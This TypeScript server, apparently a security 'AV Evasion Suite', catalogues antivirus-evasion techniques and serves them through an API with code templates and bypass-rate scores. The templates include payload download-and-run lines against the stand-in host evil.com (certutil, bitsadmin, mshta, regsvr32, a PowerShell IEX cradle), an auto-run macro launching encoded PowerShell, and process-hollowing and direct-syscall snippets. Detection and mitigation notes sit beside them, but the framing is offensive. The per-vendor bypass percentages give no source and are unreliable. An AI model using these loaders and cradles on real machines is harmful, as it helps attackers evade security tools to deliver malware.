/**
 * SECURITI AV Evasion Suite
 * Port: 3118
 * Purpose: Demonstrate antivirus/malware evasion techniques for security testing
 */

const PORT = 3118;

interface EvasionTechnique {
  id: string;
  name: string;
  category: 'static' | 'dynamic' | 'memory' | 'lotl' | 'file';
  difficulty: 'beginner' | 'intermediate' | 'advanced' | 'expert';
  effectiveness: number;
  platforms: string[];
  description: string;
  howItWorks: string;
  detectionMethods: string[];
  mitigation: string[];
  codeExample: string;
  avBypassRate: Record<string, number>;
}

// Comprehensive evasion techniques database
const evasionTechniques: EvasionTechnique[] = [
  // STATIC EVASION
  {
    id: 'xor-encoding',
    name: 'XOR Encoding',
    category: 'static',
    difficulty: 'beginner',
    effectiveness: 65,
    platforms: ['windows', 'linux'],
    description: 'XOR payload with a single-byte key to avoid pattern matching',
    howItWorks: 'Each byte of payload is XORed with a key. Decryptor stub runs first to decode payload in memory.',
    detectionMethods: ['Signature of common XOR decryptor loops', 'Entropy analysis showing high entropy payload'],
    mitigation: ['Behavioral analysis', 'Emulation to decode XOR before scanning'],
    codeExample: `unsigned char payload[] = {0x4d, 0x5a, ...}; // XOR encoded\nunsigned char key = 0xAA;\nfor(int i=0; i<sizeof(payload); i++) payload[i] ^= key;\n((void(*)())payload)();`,
    avBypassRate: { 'Windows Defender': 45, 'Kaspersky': 35, 'Symantec': 40, 'McAfee': 50 }
  },
  {
    id: 'base64-encoding',
    name: 'Base64 Encoding',
    category: 'static',
    difficulty: 'beginner',
    effectiveness: 40,
    platforms: ['windows', 'linux', 'macos'],
    description: 'Encode payload as base64 string and decode at runtime',
    howItWorks: 'Payload is stored as base64 string. Runtime decoder converts back to executable code.',
    detectionMethods: ['Base64 patterns followed by decode functions', 'Common base64 alphabets'],
    mitigation: ['Decode base64 during scan', 'Look for decode+execute patterns'],
    codeExample: `char b64[] = "cGF5bG9hZA=="; // base64 payload\nint len = strlen(b64);\nchar* decoded = base64_decode(b64, len);\n((void(*)())decoded)();`,
    avBypassRate: { 'Windows Defender': 25, 'Kaspersky': 20, 'Symantec': 30, 'McAfee': 35 }
  },
  {
    id: 'aes-encryption',
    name: 'AES Encryption',
    category: 'static',
    difficulty: 'intermediate',
    effectiveness: 75,
    platforms: ['windows', 'linux'],
    description: 'Encrypt payload with AES, embed decryption key in binary',
    howItWorks: 'Payload encrypted with AES-256. Decryption key embedded (possibly obfuscated). Decrypted at runtime.',
    detectionMethods: ['AES S-box constants', 'Key schedule patterns', 'Unusual encryption in malware'],
    mitigation: ['Hook crypto APIs', 'Extract keys from memory'],
    codeExample: `unsigned char key[] = {0x01,0x02,...}; // AES key\nAES_decrypt(payload, decrypted, key);\nVirtualAllocExec(decrypted);`,
    avBypassRate: { 'Windows Defender': 60, 'Kaspersky': 55, 'Symantec': 58, 'McAfee': 62 }
  },
  {
    id: 'polymorphic',
    name: 'Polymorphic Code',
    category: 'static',
    difficulty: 'advanced',
    effectiveness: 85,
    platforms: ['windows'],
    description: 'Self-modifying code that changes each iteration',
    howItWorks: 'Engine rewrites its own code on each execution while maintaining functionality. Changes instructions but not behavior.',
    detectionMethods: ['Generic emulation', 'Behavioral analysis', 'Code normalization'],
    mitigation: ['Emulate full execution', 'Behavioral heuristics'],
    codeExample: `void polymorph() {\n  // Mutation engine changes:\n  // - Register usage\n  // - Instruction ordering\n  // - Junk code insertion\n  // - Equivalent instruction substitution\n}`,
    avBypassRate: { 'Windows Defender': 78, 'Kaspersky': 72, 'Symantec': 70, 'McAfee': 75 }
  },
  {
    id: 'metamorphic',
    name: 'Metamorphic Code',
    category: 'static',
    difficulty: 'expert',
    effectiveness: 92,
    platforms: ['windows', 'linux'],
    description: 'Completely rewrites itself including engine code',
    howItWorks: 'More advanced than polymorphism. Rewrites entire code body, not just payload. Can change engine itself.',
    detectionMethods: ['Very difficult to detect statically', 'Behavioral analysis required'],
    mitigation: ['Advanced behavioral analysis', 'Machine learning models'],
    codeExample: `// Metamorphic engine components:\n// 1. Disassembler - reads own code\n// 2. Transformer - modifies instructions\n// 3. Reassembler - writes new code`,
    avBypassRate: { 'Windows Defender': 88, 'Kaspersky': 82, 'Symantec': 80, 'McAfee': 85 }
  },
  {
    id: 'dead-code-insertion',
    name: 'Dead Code Insertion',
    category: 'static',
    difficulty: 'beginner',
    effectiveness: 35,
    platforms: ['all'],
    description: 'Insert non-executed code between real instructions',
    howItWorks: 'Adds junk instructions (NOPs, meaningless math) between real code to break signatures.',
    detectionMethods: ['Pattern normalization removes dead code', 'Control flow analysis'],
    mitigation: ['Control flow graph analysis', 'Dead code elimination'],
    codeExample: `real_instruction();\njunk1(); // xor eax,eax\njunk2(); // add esp,4\nreal_instruction2();`,
    avBypassRate: { 'Windows Defender': 30, 'Kaspersky': 25, 'Symantec': 28, 'McAfee': 32 }
  },
  {
    id: 'string-obfuscation',
    name: 'String Obfuscation',
    category: 'static',
    difficulty: 'beginner',
    effectiveness: 55,
    platforms: ['all'],
    description: 'Hide sensitive strings from static analysis',
    howItWorks: 'Strings are encrypted or constructed at runtime using stack operations or character arrays.',
    detectionMethods: ['String decryption hooks', 'Stack string detection'],
    mitigation: ['Runtime string extraction', 'API hooking'],
    codeExample: `// Stack strings\nchar str[] = { 't', 'e', 's', 't', 0 };\n// Or XOR encoded strings\ndecrypt_string(encrypted_str);`,
    avBypassRate: { 'Windows Defender': 48, 'Kaspersky': 42, 'Symantec': 45, 'McAfee': 50 }
  },
  {
    id: 'api-hashing',
    name: 'API Name Hashing',
    category: 'static',
    difficulty: 'intermediate',
    effectiveness: 70,
    platforms: ['windows'],
    description: 'Resolve APIs by hash instead of name',
    howItWorks: 'Instead of calling CreateProcessA by name, compute hash and walk PEB to find matching export.',
    detectionMethods: ['Hash computation detection', 'PEB walking patterns'],
    mitigation: ['Hook LdrGetProcedureAddress', 'Monitor API resolution'],
    codeExample: `DWORD hash = compute_hash("CreateProcessA");\nFARPROC addr = get_proc_by_hash(hash);\naddr(params);`,
    avBypassRate: { 'Windows Defender': 65, 'Kaspersky': 58, 'Symantec': 60, 'McAfee': 63 }
  },
  
  // DYNAMIC EVASION
  {
    id: 'vm-detection',
    name: 'VM/Sandbox Detection',
    category: 'dynamic',
    difficulty: 'intermediate',
    effectiveness: 80,
    platforms: ['windows'],
    description: 'Detect if running in virtual machine or sandbox',
    howItWorks: 'Checks for VM artifacts: MAC addresses, registry keys, processes, drivers, hardware identifiers.',
    detectionMethods: ['Sandbox environment randomization', 'Anti-VM detection bypass'],
    mitigation: ['Patch detection checks', 'Use bare-metal analysis'],
    codeExample: `// Check VM registry keys\nRegOpenKey(HKEY_LOCAL_MACHINE, "SOFTWARE\\VMware", &key);\n// Check MAC address prefix 00:0C:29, 00:50:56\n// Check CPUID for hypervisor bit`,
    avBypassRate: { 'Windows Defender': 70, 'Kaspersky': 68, 'Symantec': 65, 'McAfee': 72 }
  },
  {
    id: 'debugger-detection',
    name: 'Debugger Detection',
    category: 'dynamic',
    difficulty: 'intermediate',
    effectiveness: 75,
    platforms: ['windows', 'linux'],
    description: 'Detect if being debugged by analyst',
    howItWorks: 'Multiple techniques: IsDebuggerPresent, timing checks, hardware breakpoints, NtGlobalFlag.',
    detectionMethods: ['Anti-anti-debug plugins', 'Kernel-level debugging'],
    mitigation: ['Hide debugger presence', 'Use VM introspection'],
    codeExample: `if(IsDebuggerPresent()) exit(0);\n// Timing check\nQueryPerformanceCounter(&start);\n// ... do something ...\nQueryPerformanceCounter(&end);\nif(end-start > threshold) exit(0);`,
    avBypassRate: { 'Windows Defender': 65, 'Kaspersky': 62, 'Symantec': 60, 'McAfee': 64 }
  },
  {
    id: 'user-interaction',
    name: 'User Interaction Check',
    category: 'dynamic',
    difficulty: 'beginner',
    effectiveness: 60,
    platforms: ['windows'],
    description: 'Require mouse movement/clicks before executing',
    howItWorks: 'Malware waits for user interaction signals indicating real user, not sandbox.',
    detectionMethods: ['Simulate user input in sandbox', 'Hook input APIs'],
    mitigation: ['Inject input events', 'Bypass checks dynamically'],
    codeExample: `while(true) {\n  GetCursorPos(&pt);\n  if(pt.x != last_x || pt.y != last_y) break;\n  Sleep(100);\n}\n// User moved mouse, proceed with payload`,
    avBypassRate: { 'Windows Defender': 55, 'Kaspersky': 52, 'Symantec': 50, 'McAfee': 54 }
  },
  {
    id: 'delay-execution',
    name: 'Time-Based Evasion',
    category: 'dynamic',
    difficulty: 'beginner',
    effectiveness: 45,
    platforms: ['all'],
    description: 'Delay execution to evade time-limited sandboxes',
    howItWorks: 'Sleeps for extended period knowing many sandboxes have short analysis windows.',
    detectionMethods: ['Time acceleration in sandbox', 'Skip sleep calls'],
    mitigation: ['Accelerate time', 'Patch sleep functions'],
    codeExample: `Sleep(300000); // Sleep 5 minutes\n// Many sandboxes timeout after 2-3 minutes\nexecute_payload();`,
    avBypassRate: { 'Windows Defender': 38, 'Kaspersky': 35, 'Symantec': 32, 'McAfee': 40 }
  },
  {
    id: 'rdsc-timing',
    name: 'RDTSC Timing Check',
    category: 'dynamic',
    difficulty: 'advanced',
    effectiveness: 72,
    platforms: ['windows', 'linux'],
    description: 'Use RDTSC instruction for anti-debugging',
    howItWorks: 'Measures time between instructions. Debuggers slow execution significantly.',
    detectionMethods: ['Hardware virtualization', 'RDTSC emulation'],
    mitigation: ['Emulate RDTSC accurately', 'Use hardware debug registers'],
    codeExample: `__asm {\n  rdtsc\n  mov start, eax\n}\n// ... critical code ...\n__asm {\n  rdtsc\n  sub eax, start\n  cmp eax, threshold\n  jb detected_debugger\n}`,
    avBypassRate: { 'Windows Defender': 68, 'Kaspersky': 62, 'Symantec': 60, 'McAfee': 65 }
  },

  // MEMORY-BASED EVASION
  {
    id: 'process-hollowing',
    name: 'Process Hollowing',
    category: 'memory',
    difficulty: 'advanced',
    effectiveness: 88,
    platforms: ['windows'],
    description: 'Execute code in context of legitimate process',
    howItWorks: 'Creates suspended process, unmaps original memory, writes malicious code, resumes thread.',
    detectionMethods: ['Memory forensics', 'Thread context analysis', ' hollowing hooks'],
    mitigation: ['Hook NtUnmapViewOfSection', 'Monitor process creation'],
    codeExample: `CreateProcess(target, ..., CREATE_SUSPENDED);\nNtUnmapViewOfSection(process, baseAddr);\nVirtualAllocEx(process, baseAddr, size);\nWriteProcessMemory(process, baseAddr, payload);\nResumeThread(thread);`,
    avBypassRate: { 'Windows Defender': 82, 'Kaspersky': 78, 'Symantec': 75, 'McAfee': 80 }
  },
  {
    id: 'process-doppelganging',
    name: 'Process Doppelgängering',
    category: 'memory',
    difficulty: 'expert',
    effectiveness: 95,
    platforms: ['windows'],
    description: 'Use NTFS transaction for code execution',
    howItWorks: 'Exploits NTFS transactions to create process from modified file without touching disk.',
    detectionMethods: ['Transaction monitoring', 'File system filters'],
    mitigation: ['NTFS transaction logging', 'Kernel callbacks'],
    codeExample: `hTrans = CreateTransaction(NULL, 0, 0, 0, 1000, NULL, "name");\nCreateFileTransacted(exe_path, hTrans);\nWriteModifiedContent(hTrans, payload);\nCreateProcessTransactional(exe_path, hTrans);`,
    avBypassRate: { 'Windows Defender': 90, 'Kaspersky': 85, 'Symantec': 82, 'McAfee': 88 }
  },
  {
    id: 'module-stomping',
    name: 'Module Stomping',
    category: 'memory',
    difficulty: 'advanced',
    effectiveness: 85,
    platforms: ['windows'],
    description: 'Overwrite legitimate DLL memory with malicious code',
    howItWorks: 'Loads legitimate DLL, overwrites its code section with payload while keeping headers valid.',
    detectionMethods: ['Module integrity checking', 'Memory scanning'],
    mitigation: ['Protect module memory', 'Integrity verification'],
    codeExample: `hMod = LoadLibrary("legit.dll");\n// Find code section\nVirtualProtect(codeSection, size, PAGE_EXECUTE_READWRITE);\nmemcpy(codeSection, payload, size);\nExecutePayload();`,
    avBypassRate: { 'Windows Defender': 80, 'Kaspersky': 76, 'Symantec': 73, 'McAfee': 78 }
  },
  {
    id: 'syscall-direct',
    name: 'Direct Syscall Invocation',
    category: 'memory',
    difficulty: 'advanced',
    effectiveness: 87,
    platforms: ['windows'],
    description: 'Bypass usermode API hooking via direct syscalls',
    howItWorks: 'Uses assembly to invoke syscalls directly, bypassing ntdll hooks placed by AV/EDR.',
    detectionMethods: ['Syscall hooking at kernel level', 'ETW monitoring'],
    mitigation: ['Kernel-level syscall monitoring', 'ETW syscall events'],
    codeExample: `// Direct NtAllocateVirtualMemory syscall\nmov r10, rcx\nmov eax, 0x18 // Syscall number\nsyscall\nret`,
    avBypassRate: { 'Windows Defender': 84, 'Kaspersky': 80, 'Symantec': 77, 'McAfee': 82 }
  },

  // LIVING OFF THE LAND
  {
    id: 'certutil',
    name: 'CertUtil Abuse',
    category: 'lotl',
    difficulty: 'beginner',
    effectiveness: 70,
    platforms: ['windows'],
    description: 'Use Windows certutil for file download/encoding',
    howItWorks: 'Leverages built-in certutil tool to download payloads or decode base64 files.',
    detectionMethods: ['Certutil command-line logging', 'Parent process analysis'],
    mitigation: ['AppLocker/WDAC rules', 'Command-line auditing'],
    codeExample: `certutil -urlcache -split -f http://evil.com/payload.exe C:\\temp\\p.exe\ncertutil -decode payload.b64 decoded.exe`,
    avBypassRate: { 'Windows Defender': 55, 'Kaspersky': 50, 'Symantec': 48, 'McAfee': 52 }
  },
  {
    id: 'bitsadmin',
    name: 'BitsAdmin Download',
    category: 'lotl',
    difficulty: 'beginner',
    effectiveness: 68,
    platforms: ['windows'],
    description: 'Use BITS for background file downloads',
    howItWorks: 'Background Intelligent Transfer Service can download files, often not monitored by security tools.',
    detectionMethods: ['BITS job creation alerts', 'Network monitoring'],
    mitigation: ['Disable BITS for users', 'Monitor new jobs'],
    codeExample: `bitsadmin /transfer myjob /download /priority high http://evil.com/payload.exe C:\\temp\\p.exe`,
    avBypassRate: { 'Windows Defender': 52, 'Kaspersky': 48, 'Symantec': 45, 'McAfee': 50 }
  },
  {
    id: 'mshta',
    name: 'Mshta Execution',
    category: 'lotl',
    difficulty: 'intermediate',
    effectiveness: 75,
    platforms: ['windows'],
    description: 'Execute scripts via mshta (HTML Application host)',
    howItWorks: 'mshta can execute VBScript/JScript embedded in HTML, bypassing some restrictions.',
    detectionMethods: ['Mshta execution alerts', 'HTA file creation'],
    mitigation: ['Block mshta via AppLocker', 'Script execution policies'],
    codeExample: `mshta http://evil.com/payload.hta\nmshta vbscript:Close(Execute("cmd /c calc.exe":window.close))`,
    avBypassRate: { 'Windows Defender': 60, 'Kaspersky': 55, 'Symantec': 52, 'McAfee': 58 }
  },
  {
    id: 'regsvr32',
    name: 'Regsvr32 Scriptlet Execution',
    category: 'lotl',
    difficulty: 'intermediate',
    effectiveness: 73,
    platforms: ['windows'],
    description: 'Execute COM scriptlets via regsvr32',
    howItWorks: '"Squiblytwo" technique - loads remote SCT file containing script code.',
    detectionMethods: ['Regsvr32 with scriptlets alert', 'COM object monitoring'],
    mitigation: ['AppLocker rules', 'Scriptlet registration blocking'],
    codeExample: `regsvr32.exe /s /i:http://evil.com/payload.sct scrobj.dll\nregsvr32.exe /u /s:i:http://evil.com/payload.sct scrobj.dll`,
    avBypassRate: { 'Windows Defender': 58, 'Kaspersky': 54, 'Symantec': 50, 'McAfee': 55 }
  },
  {
    id: 'installutil',
    name: 'InstallUtil Bypass',
    category: 'lotl',
    difficulty: 'intermediate',
    effectiveness: 72,
    platforms: ['windows'],
    description: '.NET InstallUtil to run malicious code',
    howItWorks: 'InstallUtil can load .NET assemblies and execute OnInstall method with arbitrary code.',
    detectionMethods: ['InstallUtil execution monitoring', '.NET assembly analysis'],
    mitigation: ['Constrained language mode', 'Assembly allowlists'],
    codeExample: `C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /logtoconsole=false /U payload.dll`,
    avBypassRate: { 'Windows Defender': 56, 'Kaspersky': 52, 'Symantec': 48, 'McAfee': 54 }
  },
  {
    id: 'cmstp',
    name: 'CMSTP COM Execution',
    category: 'lotl',
    difficulty: 'advanced',
    effectiveness: 74,
    platforms: ['windows'],
    description: 'Connection Manager Profile Installer for COM execution',
    howItWorks: 'CMSTP can load custom INF that executes COM objects, often bypassing application whitelisting.',
    detectionMethods: ['CMSTP execution with INF', 'COM object creation logs'],
    mitigation: ['Block CMSTP', 'INF execution policies'],
    codeExample: `cmstp.exe /s payload.inf\n// INF contains:\n[Register_COM]\n; Execute malicious COM object`,
    avBypassRate: { 'Windows Defender': 57, 'Kaspersky': 53, 'Symantec': 49, 'McAfee': 54 }
  },

  // FILE FORMAT EVASION
  {
    id: 'macro-document',
    name: 'Office Macro Payload',
    category: 'file',
    difficulty: 'intermediate',
    effectiveness: 65,
    platforms: ['windows'],
    description: 'Embed macro in Office document',
    howItWorks: 'VBA macros in .doc/.xls/.ppt can download and execute payloads when enabled.',
    detectionMethods: ['Macro scanning', 'Dynamic analysis in sandbox'],
    mitigation: ['Block macros by default', 'Attack surface reduction rules'],
    codeExample: `Sub AutoOpen()\n  Dim shell As Object\n  Set shell = CreateObject("Wscript.Shell")\n  shell.Run "powershell -enc <base64>"\nEnd Sub`,
    avBypassRate: { 'Windows Defender': 50, 'Kaspersky': 45, 'Symantec': 42, 'McAfee': 48 }
  },
  {
    id: 'hta-file',
    name: 'HTA Attack',
    category: 'file',
    difficulty: 'beginner',
    effectiveness: 62,
    platforms: ['windows'],
    description: 'HTML Application with embedded script',
    howItWorks: 'HTA files run with full privileges and can contain JScript/VBScript.',
    detectionMethods: ['HTA file detection', 'Script content analysis'],
    mitigation: ['Block HTA execution', 'Extension-based filtering'],
    codeExample: `<html>\n<head><script>\nnew ActiveXObject('WScript.Shell').Run('powershell -c payload');\n</script></head>\n<body></body></html>`,
    avBypassRate: { 'Windows Defender': 48, 'Kaspersky': 44, 'Symantec': 40, 'McAfee': 46 }
  },
  {
    id: 'lnk-payload',
    name: 'LNK Shortcut Attack',
    category: 'file',
    difficulty: 'beginner',
    effectiveness: 55,
    platforms: ['windows'],
    description: 'Malicious LNK file executing commands',
    howItWorks: 'Shortcut (.lnk) can contain command that executes when opened or viewed.',
    detectionMethods: ['LNK file parsing', 'PowerShell in LNK detection'],
    mitigation: ['LNK execution warnings', 'Show extensions'],
    codeExample: `// LNK with target:\npowershell -windowstyle hidden -c IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')`,
    avBypassRate: { 'Windows Defender': 42, 'Kaspersky': 38, 'Symantec': 35, 'McAfee': 40 }
  },
  {
    id: 'chm-help',
    name: 'CHM Help File Exploitation',
    category: 'file',
    difficulty: 'advanced',
    effectiveness: 70,
    platforms: ['windows'],
    description: 'Compiled HTML Help file executing commands',
    howItWorks: 'CHM files can execute commands via HH.EXE, often trusted by security software.',
    detectionMethods: ['CHM content inspection', 'HH.EXE child process'],
    mitigation: ['Block CHM downloads', 'HH.EXE execution policies'],
    codeExample: `// CHM with OBJECT tag\n<OBJECT appletwidth=0 appletheight=0 itemdata=cmd.exe></OBJECT>`,
    avBypassRate: { 'Windows Defender': 55, 'Kaspersky': 50, 'Symantec': 47, 'McAfee': 52 }
  }
];

// LOLBins database (subset)
const lolbins = [
  { name: 'certutil', path: 'C:\\Windows\\System32\\certutil.exe', category: 'download', abuse: 'Download files, base64 encode/decode' },
  { name: 'bitsadmin', path: 'C:\\Windows\\System32\\bitsadmin.exe', category: 'download', abuse: 'Background file downloads' },
  { name: 'mshta', path: 'C:\\Windows\\System32\\mshta.exe', category: 'execution', abuse: 'Execute HTA/VBScript/JS' },
  { name: 'regsvr32', path: 'C:\\Windows\\System32\\regsvr32.exe', category: 'execution', abuse: 'Load COM scriptlets' },
  { name: 'installutil', path: 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe', category: 'execution', abuse: 'Run .NET assemblies' },
  { name: 'cmstp', path: 'C:\\Windows\\System32\\cmstp.exe', category: 'execution', abuse: 'Execute COM objects' },
  { name: 'msiexec', path: 'C:\\Windows\\System32\\msiexec.exe', category: 'execution', abuse: 'Install packages, run custom actions' },
  { name: 'rundll32', path: 'C:\\Windows\\System32\\rundll32.exe', category: 'execution', abuse: 'Load DLL exports' },
  { name: 'wmic', path: 'C:\\Windows\\System32\\wbem\\WMIC.exe', category: 'execution', abuse: 'WMI command execution' },
  { name: 'powershell', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', category: 'execution', abuse: 'Powerful scripting, download cradle' },
  { name: 'cmd', path: 'C:\\Windows\\System32\\cmd.exe', category: 'execution', abuse: 'Command execution' },
  { name: 'cscript', path: 'C:\\Windows\\System32\\cscript.exe', category: 'execution', abuse: 'VBScript/JScript execution' },
  { name: 'wscript', path: 'C:\\Windows\\System32\\wscript.exe', category: 'execution', abuse: 'VBScript/JScript execution' },
  { name: 'forfiles', path: 'C:\\Windows\\System32\\forfiles.exe', category: 'execution', abuse: 'Execute commands on files' },
  { name: 'control', path: 'C:\\Windows\\System32\\control.exe', category: 'execution', abuse: 'Load CPL files' }
];

// Server
const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
      'Content-Type': 'application/json'
    };
    
    if (req.method === 'OPTIONS') return new Response(null, { status: 204, headers: corsHeaders });
    
    try {
      if (path === '/health' || path === '/') {
        return Response.json({
          status: 'ok',
          service: 'SECURITI AV Evasion Suite',
          version: '1.0.0',
          port: PORT,
          totalTechniques: evasionTechniques.length,
          totalLOLBins: lolbins.length,
          categories: ['static', 'dynamic', 'memory', 'lotl', 'file']
        }, { headers: corsHeaders });
      }
      
      // List all techniques
      if (path === '/api/techniques') {
        const cat = url.searchParams.get('category');
        const diff = url.searchParams.get('difficulty');
        
        let filtered = [...evasionTechniques];
        if (cat) filtered = filtered.filter(t => t.category === cat);
        if (diff) filtered = filtered.filter(t => t.difficulty === diff);
        
        return Response.json({ total: filtered.length, techniques: filtered }, { headers: corsHeaders });
      }
      
      // Get specific technique
      if (path.startsWith('/api/techniques/') && req.method === 'GET') {
        const id = path.split('/')[3];
        const tech = evasionTechniques.find(t => t.id === id);
        if (!tech) return Response.json({ error: 'Technique not found' }, { status: 404, headers: corsHeaders });
        return Response.json(tech, { headers: corsHeaders });
      }
      
      // Generate evaded payload template
      if (path === '/api/generate' && req.method === 'POST') {
        const body = await req.json();
        const { techniqueId, payloadTemplate, platform } = body;
        
        const tech = evasionTechniques.find(t => t.id === techniqueId);
        if (!tech) return Response.json({ error: 'Invalid technique ID' }, { status: 400, headers: corsHeaders });
        
        return Response.json({
          success: true,
          technique: tech.name,
          generatedTemplate: {
            description: `${tech.name} applied to payload`,
            codeExample: tech.codeExample,
            notes: [
              'This is a TEMPLATE for educational purposes only',
              'Actual implementation requires proper encoding/obfuscation',
              'Test only in isolated lab environments'
            ],
            detectionEvasions: tech.detectionMethods.map(m => `Evades: ${m}`),
            recommendedMitigations: tech.mitigation
          },
          estimatedBypassRate: tech.avBypassRate
        }, { headers: corsHeaders });
      }
      
      // Obfuscate provided code
      if (path === '/api/obfuscate' && req.method === 'POST') {
        const body = await req.json();
        const { code, methods } = body;
        
        let result = code || '';
        const appliedMethods = [];
        
        if ((methods || []).includes('base64')) {
          result = Buffer.from(result).toString('base64');
          appliedMethods.push('base64');
        }
        if ((methods || []).includes('xor')) {
          const key = Math.floor(Math.random() * 256);
          result = Buffer.from(result).map(b => b ^ key).toString('hex');
          appliedMethods.push(`xor-${key.toString(16)}`);
        }
        if ((methods || []).includes('reverse')) {
          result = result.split('').reverse().join('');
          appliedMethods.push('reverse');
        }
        
        return Response.json({
          success: true,
          originalLength: (code || '').length,
          obfuscatedLength: result.length,
          appliedMethods,
          obfuscatedCode: result,
          note: 'This is demonstration output - real obfuscation would produce executable code'
        }, { headers: corsHeaders });
      }
      
      // Environment check (simulated)
      if (path === '/api/check/environment' && req.method === 'POST') {
        // Simulated environment analysis
        return Response.json({
          success: true,
          environment: {
            os: 'Windows 10 Enterprise (simulated)',
            architecture: 'x64',
            isVM: false,
            isSandbox: false,
            hasDebugger: false,
            userInteraction: true,
            adminRights: true,
            avProducts: ['Windows Defender', 'Possible EDR'],
            suspiciousProcesses: [],
            riskLevel: 'LOW'
          },
          recommendations: [
            'Environment appears safe for testing',
            'Always use isolated VM for actual testing',
            'Snapshot before any testing'
          ]
        }, { headers: corsHeaders });
      }
      
      // LOLBins list
      if (path === '/api/lotl-binaries') {
        const cat = url.searchParams.get('category');
        let filtered = [...lolbins];
        if (cat) filtered = filtered.filter(l => l.category === cat);
        
        return Response.json({
          total: filtered.length,
          binaries: filtered
        }, { headers: corsHeaders });
      }
      
      // Test evasion effectiveness (simulated)
      if (path === '/api/test/evasion' && req.method === 'POST') {
        const body = await req.json();
        const { techniqueIds, targetAVs } = body;
        
        const results = (techniqueIds || []).map((id: string) => {
          const tech = evasionTechniques.find(t => t.id === id);
          if (!tech) return { id, error: 'Not found' };
          
          return {
            id: tech.id,
            name: tech.name,
            bypassRates: tech.avBypassRate,
            overallEffectiveness: tech.effectiveness,
            recommendation: tech.effectiveness > 80 ? 'Highly effective' : 
                                 tech.effectiveness > 60 ? 'Moderately effective' : 'Limited effectiveness'
          };
        });
        
        return Response.json({
          success: true,
          testedAt: new Date().toISOString(),
          results,
          summary: {
            totalTested: results.length,
            highlyEffective: results.filter(r => (r as any).overallEffectiveness > 80).length,
            moderatelyEffective: results.filter(r => {
              const eff = (r as any).overallEffectiveness;
              return eff > 60 && eff <= 80;
            }).length
          }
        }, { headers: corsHeaders });
      }
      
      // Statistics
      if (path === '/api/statistics') {
        const avgBypass = Object.entries(
          evasionTechniques.reduce((acc, t) => {
            Object.entries(t.avBypassRate).forEach(([av, rate]) => {
              if (!acc[av]) acc[av] = [];
              acc[av].push(rate as number);
            });
            return acc;
          }, {} as Record<string, number[]>)
        ).reduce((acc, [av, rates]) => {
          acc[av] = Math.round(rates.reduce((a, b) => a + b, 0) / rates.length);
          return acc;
        }, {} as Record<string, number>);
        
        return Response.json({
          totalTechniques: evasionTechniques.length,
          byCategory: Object.entries(
            evasionTechniques.reduce((acc, t) => {
              acc[t.category] = (acc[t.category] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          byDifficulty: Object.entries(
            evasionTechniques.reduce((acc, t) => {
              acc[t.difficulty] = (acc[t.difficulty] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          averageBypassRateByAV: avgBypass,
          topTechniques: evasionTechniques
            .sort((a, b) => b.effectiveness - a.effectiveness)
            .slice(0, 10)
            .map(t => ({ id: t.id, name: t.name, effectiveness: t.effectiveness }))
        }, { headers: corsHeaders });
      }
      
      return Response.json({
        error: 'Not Found',
        endpoints: ['GET /health', 'GET /api/techniques', 'POST /api/generate', 'POST /api/obfuscate', 
                   'POST /api/check/environment', 'GET /api/lotl-binaries', 'POST /api/test/evasion', 'GET /api/statistics']
      }, { status: 404, headers: corsHeaders });
      
    } catch (error: any) {
      return Response.json({ error: error.message }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🛡️ SECURITI AV EVASION SUITE                              ║
║   ─────────────────────────────                               ║
║   Antivirus Bypass Technique Simulator                       ║
║                                                               ║
║   Features:                                                   ║
║   • ${evasionTechniques.length} Evasion Techniques                             ║
║   • ${lolbins.length} LOLBin Database                                  ║
║   • Static/Dynamic/Memory/LotL Categories                     ║
║   • Obfuscation Engine                                        ║
║   • Effectiveness Scoring                                    ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                           ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

console.log(`[AV Evasion Suite] Started on http://localhost:${PORT}`);
